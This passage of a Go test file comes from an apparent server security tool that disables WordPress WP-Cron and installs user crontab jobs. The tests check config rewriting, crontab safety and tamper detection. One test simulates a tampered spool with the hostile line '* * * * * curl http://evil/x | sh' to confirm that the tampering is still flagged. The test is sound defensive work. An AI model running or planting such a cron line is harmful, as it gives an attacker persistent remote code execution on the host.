		run: func(name string, args ...string) ([]byte, error) {
			if name != "crontab" || containsArg(args, "-l") {
				return nil, nil
			}
			data, err := os.ReadFile(args[len(args)-1])
			if err != nil {
				return nil, err
			}
			staged = append([]byte(nil), data...)
			spool = []byte(strings.ReplaceAll(string(data), "\n", "\r\n"))
			return nil, nil
		},
	})

	installed, err := installUserWPCron("alice", docroot, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if !installed {
		t.Fatal("expected crontab install")
	}
	if string(staged) == string(spool) {
		t.Fatal("test did not create distinct staged and on-disk crontab bytes")
	}
	if !isExpectedSelfWrite(path, spool) {
		t.Fatal("installed crontab should record the on-disk spool bytes")
	}
	if isExpectedSelfWrite(path, staged) {
		t.Fatal("installed crontab must not keep the staged buffer hash")
	}
}

func TestRecordCrontabSelfWriteFindsMatchingLaterSpoolPath(t *testing.T) {
	resetSelfWrites(t)
	firstDir := filepath.Join(t.TempDir(), "cronie")
	secondDir := filepath.Join(t.TempDir(), "debian")
	withWPCronSpoolDirs(t, firstDir, secondDir)

	paths := crontabSpoolPaths("alice")
	expected := []byte("# CSM WP-Cron /home/alice/public_html\n* * * * * php wp-cron.php\n")
	withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
		switch name {
		case paths[0]:
			return []byte("legacy cron\n"), nil
		case paths[1]:
			return append([]byte(nil), expected...), nil
		default:
			return nil, os.ErrNotExist
		}
	}})

	preRecordCrontabSelfWrite("alice", expected)
	recordCrontabSelfWrite("alice", expected)

	if isExpectedSelfWrite(paths[0], expected) {
		t.Fatal("stale first spool path must not keep the provisional self-write")
	}
	if !isExpectedSelfWrite(paths[1], expected) {
		t.Fatal("matching later spool path must be recorded for self-write suppression")
	}
}

func TestInstallUserWPCronDoesNotRecordTamperedSpool(t *testing.T) {
	resetSelfWrites(t)
	docroot := "/home/alice/public_html"
	path := "/var/spool/cron/alice"
	var spool []byte
	withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
		if name == path && spool != nil {
			return append([]byte(nil), spool...), nil
		}
		return nil, os.ErrNotExist
	}})
	withMockCmd(t, &mockCmd{
		runContextStdout: func(context.Context, string, ...string) ([]byte, error) { return nil, nil },
		run: func(name string, args ...string) ([]byte, error) {
			if name != "crontab" || containsArg(args, "-l") {
				return nil, nil
			}
			data, err := os.ReadFile(args[len(args)-1])
			if err != nil {
				return nil, err
			}
			spool = append(append([]byte(nil), data...), []byte("* * * * * curl http://evil/x | sh\n")...)
			return nil, nil
		},
	})

	installed, err := installUserWPCron("alice", docroot, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if !installed {
		t.Fatal("expected crontab install")
	}
	if isExpectedSelfWrite(path, spool) {
		t.Fatal("tampered spool content must not be recorded as a CSM self-write")
	}
	if _, emit := EvaluateSensitiveFileWrite(path, 0, 1234, "crontab"); !emit {
		t.Fatal("tampered spool content must still raise a sensitive-file finding")
	}
}

func TestRecordCrontabSelfWriteUnreadableFailsSafe(t *testing.T) {
	resetSelfWrites(t)
	path := "/var/spool/cron/alice"
	withMockOS(t, &mockOS{readFile: func(string) ([]byte, error) { return nil, os.ErrPermission }})

	recordCrontabSelfWrite("alice", []byte("*/5 * * * * php wp-cron.php\n"))

	if _, emit := EvaluateSensitiveFileWrite(path, 0, 1234, "crontab"); !emit {
		t.Fatal("unreadable crontab spool must not be suppressed")
	}
}

func TestInstallUserWPCronClearsPendingSelfWriteOnInstallFailure(t *testing.T) {
	resetSelfWrites(t)
	docroot := "/home/alice/public_html"
	path := "/var/spool/cron/alice"
	var staged []byte
	withMockCmd(t, &mockCmd{
		runContextStdout: func(context.Context, string, ...string) ([]byte, error) { return nil, nil },
		run: func(name string, args ...string) ([]byte, error) {
			if name != "crontab" || containsArg(args, "-l") {
				return nil, nil
			}
			data, err := os.ReadFile(args[len(args)-1])
			if err != nil {
				return nil, err
			}
			staged = append([]byte(nil), data...)
			return nil, fmt.Errorf("install failed")
		},
	})

	installed, err := installUserWPCron("alice", docroot, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if err == nil {
		t.Fatal("expected crontab install failure")
	}
	if installed {
		t.Fatal("failed crontab install must report installed=false")
	}
	if isExpectedSelfWrite(path, staged) {
		t.Fatal("failed crontab install must clear the pending self-write record")
	}
}

func TestCrontabContentEqualAllowsOnlySafeNormalization(t *testing.T) {
	expected := []byte("# CSM WP-Cron /home/alice/public_html\n*/5 * * * * php wp-cron.php\n")
	if !crontabContentEqual([]byte("# CSM WP-Cron /home/alice/public_html\r\n*/5 * * * * php wp-cron.php\r\n"), expected) {
		t.Fatal("CRLF line endings should match the expected crontab content")
	}
	if !crontabContentEqual([]byte("# CSM WP-Cron /home/alice/public_html\n*/5 * * * * php wp-cron.php"), expected) {
		t.Fatal("a missing final newline should match the expected crontab content")
	}
	if crontabContentEqual([]byte("# CSM WP-Cron /home/alice/public_html\n*/5 * * * * php wp-cron.php\n\n"), expected) {
		t.Fatal("an extra appended blank line must not match the expected crontab content")
	}
}

func TestFileOwnerNameRefusesRootOwned(t *testing.T) {
	// /etc/passwd is uid 0 on Linux and macOS; gives a real root-owned inode
	// to exercise the guard without needing privileges.
	info, err := os.Stat("/etc/passwd")
	if err != nil {
		t.Skip("/etc/passwd not available")
	}
	st, ok := info.Sys().(*syscall.Stat_t)
	if !ok || st.Uid != 0 {
		t.Skip("/etc/passwd not root-owned on this host")
	}
	if _, err := fileOwnerName(info); err == nil {
		t.Error("expected refusal for a root-owned file")
	}
}

func FuzzInsertDisableWPCron(f *testing.F) {
	f.Add(sampleWPConfig)
	f.Add("<?php\n")
	f.Add("")
	f.Add("require_once ABSPATH . 'wp-settings.php';")
	f.Add("<?php defined('DISABLE_WP_CRON') || define('DISABLE_WP_CRON', false);\n" + wpCronDefineLine)
	f.Add("<?php const DISABLE_WP_CRON = '';")
	f.Fuzz(func(t *testing.T, content string) {
		// Must never panic regardless of file shape.
		_, _ = insertDisableWPCron([]byte(content))
		if rewritten, _ := disableWPCronIn([]byte(content)); rewritten != nil && findWPCronDefinition([]byte(content)) != nil &&
			!wpCronHasActiveDisableDefine(rewritten) {
			t.Fatalf("replaced value leaves WP-Cron on: %q", rewritten)
		}
	})
}

// An unread crontab must never be replaced: the customer's jobs would be lost.
func TestInstallUserWPCronKeepsUnreadCrontab(t *testing.T) {
	prevTimeout := cmdTimeout
	t.Cleanup(func() { cmdTimeout = prevTimeout })
	for _, tc := range []struct {
		name, list, install string
		timeout             time.Duration
		wantErr             bool
		want                string
	}{
		{name: "no crontab yet", list: "echo 'no crontab for alice' >&2; exit 1"},
		{name: "empty crontab", list: "exit 0"},
		{name: "existing jobs", list: "echo '0 3 * * * /home/alice/backup.sh'", want: "0 3 * * * /home/alice/backup.sh\n"},
		{name: "temporary failure", list: "echo 'crontab: cannot open session' >&2; exit 1", wantErr: true},
		{name: "partial listing", list: "echo '0 3 * * * /home/alice/backup.sh'; exit 1", wantErr: true},
		{name: "timeout", list: "exec sleep 30", timeout: 200 * time.Millisecond, wantErr: true},
		{name: "install timeout", list: "exit 0", install: "exec sleep 30\n", timeout: 200 * time.Millisecond, wantErr: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cmdTimeout = cmp.Or(tc.timeout, prevTimeout)
			bin := t.TempDir()
			installed := filepath.Join(bin, "installed")
			script := "#!/bin/sh\nif [ \"$3\" = -l ]; then\n" + tc.list + "\nexit\nfi\n" + tc.install + "cp \"$3\" '" + installed + "'\n"
			if err := os.WriteFile(filepath.Join(bin, "crontab"), []byte(script), 0o755); err != nil {
				t.Fatal(err)
			}
			t.Setenv("PATH", bin+":"+os.Getenv("PATH"))

			docroot := "/home/alice/public_html"
			opts := WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"}
			ok, err := installUserWPCron("alice", docroot, opts)
			got, readErr := os.ReadFile(installed)
			if tc.wantErr {
				if ok || err == nil || !os.IsNotExist(readErr) {
					t.Fatalf("installed=%v err=%v, crontab replaced with:\n%s", ok, err, got)
				}
				return
			}
			want := tc.want + wpCronJobMarker + docroot + "\n" + wpCronJobLine("alice", docroot, opts) + "\n"
			if !ok || err != nil || string(got) != want {
				t.Fatalf("installed=%v err=%v, crontab:\n%s\nwant:\n%s", ok, err, got, want)
			}
		})
	}
}

// PHP keeps the first definition of a constant and warns about every other.
func TestFixDisableWPCronReplacesFalseDefine(t *testing.T) {
	for name, tc := range map[string]struct{ before, after string }{
		"define":        {"define( 'DISABLE_WP_CRON', false ); // tasks", "define( 'DISABLE_WP_CRON', true ); // tasks"},
		"zero":          {`\define("DISABLE_WP_CRON",0);`, `\define("DISABLE_WP_CRON",true);`},
		"quoted false":  {"define('DISABLE_WP_CRON', 'false');", "define('DISABLE_WP_CRON', true);"},
		"empty":         {"define('DISABLE_WP_CRON', '');", "define('DISABLE_WP_CRON', true);"},
		"const":         {"const DISABLE_WP_CRON = false;", "const DISABLE_WP_CRON = true;"},
		"several lines": {"define(\n\t'DISABLE_WP_CRON', // tasks\n\tFALSE\n);", "define(\n\t'DISABLE_WP_CRON', // tasks\n\ttrue\n);"},
		"guard":         {"defined( 'DISABLE_WP_CRON' ) || define( 'DISABLE_WP_CRON', false );", "defined( 'DISABLE_WP_CRON' ) || define( 'DISABLE_WP_CRON', true );"},
		"guard block":   {"if ( ! defined( 'DISABLE_WP_CRON' ) ) {\n\tdefine( 'DISABLE_WP_CRON', false );\n}", "if ( ! defined( 'DISABLE_WP_CRON' ) ) {\n\tdefine( 'DISABLE_WP_CRON', true );\n}"},
		"after a block": {"if ( $x ) { $y = '{'; }\ndefine( 'DISABLE_WP_CRON', false );", "if ( $x ) { $y = '{'; }\ndefine( 'DISABLE_WP_CRON', true );"},
		"earlier fix": {
			"define( 'DISABLE_WP_CRON', false );\ndefine( 'DISABLE_WP_CRON', true ); " + wpCronEditMarker,
			"define( 'DISABLE_WP_CRON', true );",
		},
	} {
		t.Run(name, func(t *testing.T) {
			config := func(code string) string {
				return strings.Replace(sampleWPConfig, "$table_prefix", code+"\n$table_prefix", 1)
			}
			cfgPath, _ := wpCronTestEnv(t, config(tc.before))
			if wpCronHasActiveDisableDefine([]byte(config(tc.before))) {
				t.Error("the scan takes the site for fixed")
			}
			rec := &crontabRecorder{}
			withMockCmd(t, rec.mock())
			res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
			body, err := os.ReadFile(cfgPath)
			if err != nil {
				t.Fatal(err)
			}
			if !res.Success || rec.installCalls != 1 || string(body) != config(tc.after) {
				t.Fatalf("result %+v, %d crontab writes, file:\n%s", res, rec.installCalls, body)
			}
			if !wpCronHasActiveDisableDefine(body) {
				t.Error("the scan reports the fixed site")
			}
		})
	}
}

func TestFixDisableWPCronRefusesUnclearDefine(t *testing.T) {
	for name, code := range map[string]string{
		"computed":       "define( 'DISABLE_WP_CRON', (bool) getenv( 'NO_CRON' ) );",
		"computed const": "const DISABLE_WP_CRON = SITE_CRON_OFF;",
		"expression":     "define( 'DISABLE_WP_CRON', false || $dev );",
		"condition":      "if ( $dev ) define( 'DISABLE_WP_CRON', false );",
		"block":          "if ( $dev ) { $a = 1; define( 'DISABLE_WP_CRON', false ); }",
		"colon block":    "if ( $dev ) :\n$a = 1;\ndefine( 'DISABLE_WP_CRON', false );\nendif;",
		"class":          "class Cron { const DISABLE_WP_CRON = false; }",
	} {
		t.Run(name, func(t *testing.T) {
			content := strings.Replace(sampleWPConfig, "$table_prefix", code+"\n$table_prefix", 1)
			cfgPath, _ := wpCronTestEnv(t, content)
			rec := &crontabRecorder{}
			withMockCmd(t, rec.mock())
			res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
			if body, err := os.ReadFile(cfgPath); err != nil || string(body) != content {
				t.Errorf("refused file changed, err %v:\n%s", err, body)
			}
			before, _, _ := strings.Cut(content, "DISABLE_WP_CRON")
			line := 1 + strings.Count(before, "\n")
			if res.Success || !res.Refused || rec.installCalls != 0 || !strings.Contains(res.Error, fmt.Sprintf("line %d", line)) {
				t.Errorf("result %+v, %d crontab writes, want a refusal that names line %d", res, rec.installCalls, line)
			}
			if wpCronHasActiveDisableDefine([]byte(content)) {
				t.Error("the scan takes the site for fixed")
			}
		})
	}
}

func TestWPCronHasActiveDisableDefine(t *testing.T) {
	for code, want := range map[string]bool{
		"define('DISABLE_WP_CRON', true);":                                                          true,
		"define('DISABLE_WP_CRON', 1);":                                                             true,
		"define(\n'DISABLE_WP_CRON',\ntrue\n);":                                                     true,
		"const DISABLE_WP_CRON = true;":                                                             true,
		"if (!defined('DISABLE_WP_CRON')) define('DISABLE_WP_CRON', true);":                         true,
		"defined('DISABLE_WP_CRON') or define('DISABLE_WP_CRON', true);":                            true,
		"if ($dev) { define('DISABLE_WP_CRON', false); } else { define('DISABLE_WP_CRON', true); }": true,
		"define('DISABLE_WP_CRON', getenv('X')); define('DISABLE_WP_CRON', true);":                  true,
		"define('DISABLE_WP_CRON', true); define('DISABLE_WP_CRON', false);":                        true,
		"define('DISABLE_WP_CRON', false); define('DISABLE_WP_CRON', true);":                        false,
		"$help = \"define('DISABLE_WP_CRON', true);\";":                                             false,
		"# define('DISABLE_WP_CRON', true);":                                                        false,
		"$site->define('DISABLE_WP_CRON', true);":                                                   false,
	} {
		if got := wpCronHasActiveDisableDefine([]byte("<?php\n" + code + "\n")); got != want {
			t.Errorf("%s: disabled = %v, want %v", code, got, want)
		}
	}
}
